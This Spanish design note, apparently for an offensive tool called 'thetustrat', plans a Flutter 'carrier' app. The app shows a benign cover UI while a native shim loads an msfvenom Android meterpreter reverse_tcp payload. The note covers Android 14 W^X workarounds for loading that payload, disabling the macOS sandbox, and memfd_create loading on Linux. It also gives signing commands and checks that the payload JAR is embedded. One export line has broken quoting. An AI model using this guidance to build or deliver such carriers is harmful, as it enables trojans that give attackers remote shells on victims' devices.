# Flutter carriers — viabilidad, toolchain pineado y post-condiciones

Fecha: 2026-12-01 · Ámbito: BUILD y toolchain (no payload, no evasión).
Fuentes: `flutter/flutter@3.50.1` (`gradle_utils.dart`, `build_*.dart`, `visual_studio.dart`),
`dl.google.com/android/repository/repository2-3.xml`, `releases_macos.json`/`releases_linux.json`,
docs.flutter.dev, developer.android.com. Todos los hashes/versiones verificados contra upstream.

## 1. Veredicto corto

- **APK: viable.** Carrier propio, firma válida, build reproducible; sin los problemas de
  split-APK ni firma v2/v3 que rompen la ruta apktool-injection del legacy.
- **Escritorio: peor que la propuesta original.** Flutter desktop **no cross-compila**
  (literales en el código: `"build windows" only supported on Windows hosts` / `"build linux"
  only supported on Linux hosts` / `"build macos" only supported on macOS hosts` — `build_windows.dart:75`,
  `build_linux.dart:107`, `build_macos.dart:81`). Unificar bajo Flutter **mata el cross-compile
  mingw-w64 `windows-x64-gnu`** que PLAN §3c ya tenía resuelto desde Linux/macOS: regresión de
  alcance, no ganancia.
- **No es evasión.** Play Protect ve el payload igual o peor. El carrier mejora *robustez de
  empaquetado*, no undetectabilidad.

## 2. Arquitectura del carrier (Dart vs nativo)

Un solo proyecto (`flutter create --platforms=android,windows,macos,linux .`):

- **Dart** (`lib/main.dart`): UI benigna, cero referencias al payload. Un `MethodChannel` fijo
  (p. ej. `thetustrat/loader`) para invocar lo nativo.
- **Android — Kotlin** (`android/app/src/main/kotlin/.../MainActivity.kt`): punto de entrada nativo;
  aquí va la carga del artefacto msfvenom. **Restricción dura API 34+**: todo fichero cargado
  dinámicamente debe marcarse *read-only* **en el momento de escritura**; Android 14+ lanza
  excepción si es writable (W^X). Es el error #1 de esta ruta.
- **Android — artefacto**: `msfvenom -p android/meterpreter/reverse_tcp ... -f raw` produce un **JAR**,
  no un `.so` ni un `.dex` suelto: `lib/msf/core/payload/android.rb` (`generate_jar`) empaqueta
  `classes.dex` + `AndroidManifest.xml` + `resources.arsc` y lo firma con `sign_jar`. El nativo debe
  extraer `classes.dex` de ese JAR y cargarlo vía `DexClassLoader`.
- **Windows — C++** (`windows/runner/`): runner Flutter desktop = C++/CMake. `BINARY_NAME` en
  `windows/CMakeLists.txt`.
- **macOS — Swift/ObjC** (`macos/Runner/`): **sandbox** (`com.apple.security.app-sandbox`) y
  `com.apple.security.cs.*` bloquean `dlopen` de rutas arbitrarias y carga de código; un carrier con
  carga dinámica necesita desactivar sandbox.
- **Linux — C** (`linux/runner/`): payload ELF → `memfd_create`/`dlopen` o `execve`.

**Sin duplicar la app Dart**: toda la UI/orquestación en `lib/`. Lo que se duplica es el *shim nativo*
por plataforma (~50-100 líneas × 4). Mejor en un **plugin Flutter federado** (`packages/thetustrat_loader/`
con `android/`, `windows/`, `macos/`, `linux/`) que en el `runner/`: se versiona y testea aparte.
Trade-off: un plugin añade `flutter pub get` network-dependiente en cada build.

## 3. Toolchain pineado (verificado 2026-12-01)

Instalación en `~/.local/share/thetustrat/<tool>/`, sin root, con SHA256 del proveedor.

| Componente | Versión pin | SHA256 |
|---|---|---|
| Flutter SDK macOS arm64 | 3.50.1 (stable 2026-11-20, Dart 3.14.0) | `872883d49965e0cc1d8e477d2d87f2f45930d13f94b34889e53783586f04c715` |
| Flutter SDK macOS x64 | 3.50.1 | `5c3d3bbabc8edd58eb98605047c59c31a82895cfe7d119318d0f62cdbd5d47ed` |
| Flutter SDK Linux x64 | 3.50.1 (`.tar.xz`) | `4ad17fc8462fbcef2ba19ff4a78c0a16b7147fde1add8578e267ea62cdb92678` |
| Android cmdline-tools | 23.0 (build 16111833) | mac-arm64 `ad03dc49bfacfd52c110b14104ea548b8a07e830` · linux `e025545c62a8e64c7559119566a569fb1dec5f60` · win `57d04f2d75eb8e8fffc5000a987e5de4b5a63e9d` |
| platform-tools | 37.0.3 | darwin `d48920e2650321710b4d15d3acd9e277d59cd55b` · linux `e1579b288a7ae4e9bc28dedec6a154d78b3c04ed` |
| build-tools | 37.0.0 | macosx `eb080751b2b2028eb3604f571027d6f7b3c46321` · linux `70954e99f4c3d9d46ee70fa32624672fe7cd6ebe` |
| platform android-36 (r02) | — | `2c1a80dd4d9f7d0e6dd336ec603d9b5c55a6f576` |
| JDK | Temurin 17 LTS | checksum vía API Adoptium `v3/assets/latest/17/ga` |
| Gradle distribución | 9.5.0 | `gradle-9.5.0-all.zip` = `a3c4ba4aca8f0075688b9c5b18939fd28e8cb4357c227da5c1d9f38343791439` |

**Pines del template Flutter 3.50.1** (`gradle_utils.dart`, source of truth upstream):

```
templateDefaultGradleVersion        = 9.5.0     templateAndroidGradlePluginVersion = 9.3.1
templateKotlinGradlePluginVersion   = 2.4.20    compileSdk / targetSdk             = 36
minSdkVersion = 24   ndkVersion = 28.2.13676358   minBuildToolsVersion = 28.0.3
errorJavaMinVersionAndroid = 17.0.0   oneMajorVersionHigherJavaVersion = '26'
```

**JDK 17 es floor, no techo.** Gradle 9.5.0 corre en JVM **17–26** (matrix oficial); Flutter acepta
17 como mínimo y tolera 26. JDK 26 funciona, pero Gradle 9.5 + AGP 9.3 no es la combo que Flutter
prueba en CI → **pinear JDK 17 explícitamente**, nunca usar el `java` del PATH:

```bash
export THETUSTRAT_HOME="$HOME/.local/share/thetustrat"
export JAVA_HOME="$THETUSTRAT_HOME/jdk/17"; export PATH="$JAVA_HOME/bin:$PATH"   # solo en el subshell
export ANDROID_SDK_ROOT="$ANDROID_HOME="$THETUSTRAT_HOME/android-sdk"
sdkmanager --sdk_root="$ANDROID_SDK_ROOT" --licenses   # yes | ... (no interactivo)
```

**Flutter SDK pin es frágil**: `flutter` se auto-muta (`flutter upgrade`, escribe `bin/cache/`, exige
`git`). Verificar SHA256 del tarball al instalar **y** `flutter --version` en cada run de doctor,
fallando si no es 3.50.1. Añadir `distributionSha256Sum=a3c4ba…1439` al `gradle-wrapper.properties`
(el template 3.50.1 no lo trae) mejora reproducibilidad: el wrapper solo verifica si la clave existe.

## 4. Comandos de build (APK) y post-condiciones

```bash
flutter create --platforms=android --org com.lab --project-name carrier "$RUN/carrier"
#   -> android/app/src/main/kotlin/.../MainActivity.kt  (shim nativo)
#   -> android/app/src/main/assets/payload/<stage>.jar  (artefacto msfvenom)
cd "$RUN/carrier"
flutter build apk --release --no-tree-shake-icons      # o --split-per-abi

# El template 3.50.1 firma release con la DEBUG key:
#   android/app/build.gradle.kts -> signingConfig = signingConfigs.getByName("debug")
# Patchear a signingConfig release propia + android/key.properties ANTES de compilar.
apksigner sign --ks "$THETUSTRAT_HOME/keystore/carrier.jks" --ks-key-alias carrier \
  --ks-pass env:KS_PASS --key-pass env:KEY_PASS \
  --v1-signing-enabled true --v2-signing-enabled true --v3-signing-enabled true \
  --min-sdk-version 24 --out "$RUN/carrier-signed.apk" \
  build/app/outputs/flutter-apk/app-release.apk

apksigner verify --verbose --print-certs "$RUN/carrier-signed.apk"
zipalign -c -P 16 -v 4 "$RUN/carrier-signed.apk"
```

**Post-condiciones APK** (sin verificación no hay "Done", §3b.1):

1. Existe, `size > 0`, magic `PK\x03\x04`.
2. `apksigner verify` sale 0 con `Verified using v2 scheme: true` y `v3: true` (minSdk 24 → v2+v3).
3. El **cert SHA-256 impreso NO es el de la debug key** (digest fijo y conocido) → si coincide, el
   build se firmó con debug key: fallo.
4. `zipalign -c -P 16 -v 4` OK.
5. `aapt2 dump badging` → `targetSdkVersion:'36'`, `minSdkVersion:'24'`, package esperado.
6. El JAR de msfvenom está embebido: `unzip -l apk | grep 'assets/payload/.*\.jar'` y su SHA256
   coincide con el generado.
7. `apkanalyzer dex packages` confirma las clases del shim Kotlin en `classes.dex`.

**Post-condiciones escritorio** (el bundle entero es el artefacto):

- **Windows**: `build/windows/x64/runner/Release/<NAME>.exe` magic `MZ` + `flutter_windows.dll`,
  `msvcp140.dll`, `vcruntime140.dll`, `vcruntime140_1.dll` + `data/` (`app.so`, `icudtl.dat`).
  **Un `.exe` solo no arranca** ("Failed to load Flutter engine").
- **Linux**: `build/linux/x64/release/bundle/<NAME>` magic `ELF` + `data/` + `lib/`
  (`libflutter_linux_gtk.so`). Mismo aviso: el ELF suelto no arranca.
- **macOS**: `build/macos/Build/Products/Release/<NAME>.app` — el artefacto es el **bundle**, no el
  binario. Verificar `Contents/MacOS/<NAME>` (Mach-O) + `Contents/Frameworks/App.framework` +
  `Contents/Resources/flutter_assets/`. Release macOS genera **universal binary** por defecto:
  `lipo -info` debe mostrar ambas slices.

## 5. Requisitos Android 2026 que rompen builds

1. **targetSdk 36 obligatorio**: desde 2026-08-31 toda app nueva/update en Play debe targetear
   Android 16 (API 36). Flutter 3.50.1 ya expone `flutter.targetSdkVersion = 36`. No bajar.
2. **16 KB page sizes**: obligatorio para targetSdk API 35+ en 64-bit (Play bloquea updates desde
   2027-02-01). Flutter 3.27+ entrega `libflutter.so`/`libapp.so` alineados (engine con NDK r27)
   → **3.50.1 cumple de serie**. Requisitos: NDK **r28** (`28.2.13676358`), Gradle ≥ 8.5.1
   (9.5.0 ✓), AGP ≥ 8.5.1 (9.3.1 ✓), `zipalign -P 16` (AGP con build-tools 35+). El payload msfvenom
   es DEX, no ELF → no le afecta; **pero cualquier `.so` propio del carrier (JNI loader) sí debe
   estar alineado a 16 KB**. Verificar con `llvm-readelf -l <lib> | grep LOAD` → `Align 0x4000`.
3. **ABI splits**: Flutter 3.35+ pone `abiFilters` por defecto. `--split-per-abi` genera
   `app-arm64-v8a|armeabi-v7a|x86_64-release.apk`. En práctica el fleet moderno es arm64-v8a →
   emitir **solo arm64-v8a** reduce tamaño y simplifica la verificación. Contra: no instala en
   emuladores x86_64.
4. **minSdk 24**: el template usa `flutter.minSdkVersion = 24`. Bajarlo es error (AGP 9.x exige ≥21
   y el template asume ≥24); subirlo no aporta nada aquí.
5. **AGP 9 es salto real**: DSL Groovy removido en varios sitios, `applicationVariants` →
   `androidComponents`, **Kotlin built-in en AGP** (Flutter 3.44+ ya no declara
   `org.jetbrains.kotlin.android` — no reañadirlo).
6. **JDK**: <17 = error duro. 26 funciona (Gradle 9.5 soporta 17–26) pero 21+ con tooling estilo
   AGP 8 viejo rompe.
7. **Firma debug por defecto**: el template 3.50.1 pone
   `signingConfig = signingConfigs.getByName("debug")` en `buildTypes.release` → un `--release` sin
   keystore propio "funciona" y produce APK firmado con debug key. **Patchear el template.**

## 6. `thetustrat doctor` para esta ruta

Validar **versión mínima, no presencia**, con hint de fix accionable (§3b.3).

**Android**: Flutter == 3.50.1 exacto (y `flutter --version` sin red — `flutter` usa `git describe`) ·
cmdline-tools ≥23 (SHA256 `ad03dc…`) · platform-tools ≥37.0.0 · build-tools ≥36 (37.0.0) ·
`platforms;android-36` instalada · licencias aceptadas · `JAVA_HOME`=JDK 17 pinado (no el del PATH) ·
Gradle wrapper 9.5.0 **con** `distributionSha256Sum` · AGP 9.3.1 / Kotlin 2.4.20 · NDK r28 (solo si
hay `.so` propio) · keystore release + alias.

**Errores típicos**:

| Error | Causa | Fix |
|---|---|---|
| `Unsupported class file major version 61/65` | Gradle con JDK equivocado | `JAVA_HOME` a JDK 17 pinado |
| `Android Gradle plugin requires Java 17` | JDK < 17 | idem |
| `Minimum supported Gradle version is X` | wrapper viejo tras `flutter upgrade` | `distributionUrl` a 9.5.0 / regenerar template |
| `Failed to install the following Android SDK packages` | cmdline-tools viejo o SDK root mal | reinstalar cmdline-tools 23.0; exportar SDK root |
| `SDK location not found` | `ANDROID_HOME`/`SDK_ROOT` unset o inconsistentes | exportar ambos al mismo path |
| `Failed to find Build Tools revision 37.0.0` | build-tools ausente | sdkmanager `build-tools;37.0.0` |
| `attr ... not found` en processReleaseResources | compileSdk < el que exige un plugin | `compileSdk = 36` |
| `Duplicate class com.foo.Bar` | dex del payload colisiona con el carrier | renombrar package o aislar en classloader |
| `SecurityException: Writable dex file ... is not allowed` | **API 34+ W^X** | marcar read-only **al escribir** (`setWritable(false,false)`) antes de `DexClassLoader`; borrar+recrear si ya existe |
| `ClassNotFoundException: com.metasploit...` | se descomprimió el JAR entero, no `classes.dex` | extraer `classes.dex` |
| `INSTALL_FAILED_UPDATE_INCOMPATIBLE` | firma distinta a la instalada | `adb uninstall <pkg>` |
| `INSTALL_FAILED_INVALID_APK` | firma v1/v2 rota | re-firmar con apksigner de build-tools ≥36 |
| `apksigner` → `DOES NOT VERIFY` con v3 | apksigner viejo | usar el de build-tools 37.0.0 |
| APK instala pero no arranca | firmado con debug key / falta `assets/` | verificar post-condiciones 3 y 6 |
| Gradle se re-descarga en cada build | `GRADLE_USER_HOME` sin cachear | `GRADLE_USER_HOME=$THETUSTRAT_HOME/gradle` |

**Escritorio (por target — Flutter no cross-compila, así que el host OS se valida primero; si el host
≠ target el check falla con "no cross-compile disponible", no se intenta instalar MSVC en Linux)**:

- **Windows** (host Windows): `vswhere.exe` presente
  (`%ProgramFiles(x86)%\Microsoft Visual Studio\Installer\vswhere.exe`); VS major ≥16
  (`_minimumSupportedVersion = 16`); workload `Microsoft.VisualStudio.Workload.NativeDesktop` (IDE)
  o `Microsoft.VisualStudio.Workload.VCTools` (Build Tools); componentes
  `Microsoft.VisualStudio.Component.VC.Tools.x86.x64` y `...Component.VC.CMake.Project`. Parsear
  `vswhere -products * -format json -utf8` filtrando `isInstalled` + `installationVersion` + `packages[]`.
  *Bug upstream*: con **VS 2026** instalado Flutter elige VS2026 y el build falla aunque VS2022 esté
  bien (flutter#180481) → `vswhere` sin `-prerelease` y forzar `CMAKE_GENERATOR=Visual Studio 17 2022`.
- **Linux** (host Linux): `clang cmake ninja-build pkg-config libgtk-3-dev libstdc++-12-dev`
  (debian/ubuntu). Cross a arm64/riscv64 **solo desde host linux-x64** (`build_linux.dart:111`).
- **macOS** (host macOS): `xcode-select -p` resuelve a Xcode válido; `xcodebuild -version`;
  `xcodebuild -runFirstLaunch` ejecutado; licencia aceptada (no interactivo:
  `sudo xcodebuild -license accept`); CocoaPods solo si hay plugin con SPM.

## 7. Recomendación escéptica sobre la unificación

Unificar bajo Flutter **para escritorio es un error de alcance**:

- Se pierde el cross-compile `windows-x64-gnu` desde Linux/macOS que PLAN §3c ya tenía con
  mingw-w64 → cada target de escritorio necesita host/VM propia → CI se multiplica.
- Flutter desktop arrastra runtime completo por ejecutable (~15-20 MB: `icudtl.dat`, `app.so`,
  assets): para un carrier Windows, `.exe` + DLLs + `data/` es **más** peso y superficie que un PE
  de template C mínimo — que es justo lo que ya hace `build cpp`.
- El shim nativo hay que reimplementarlo por plataforma (C++, Swift, C) para cargar el payload:
  exactamente el trabajo que `build cpp` hace **una vez** con templates + minijinja.

**Propuesta**: Flutter como build system **solo del carrier Android** (donde la alternativa
apktool-injection es frágil con split APKs y firma v2/v3, y donde la app de cover aporta valor
real). Mantener `build cpp` (templates C, mingw-w64 + MSVC) para Windows y extenderlo igual a
Linux/macOS. Lo "unified" real es el **doctor** y el **verificador de artefactos** (un `tools.toml`,
un `doctor --fix`, un registro de post-condiciones), no el compilador. Compromiso si se quiere un
solo comando: `thetustrat carrier --platform android` (Flutter) y `--platform windows` (C template),
con el mismo esqueleto de doctor y las mismas post-condiciones (firma/MZ/ELF + bundle).
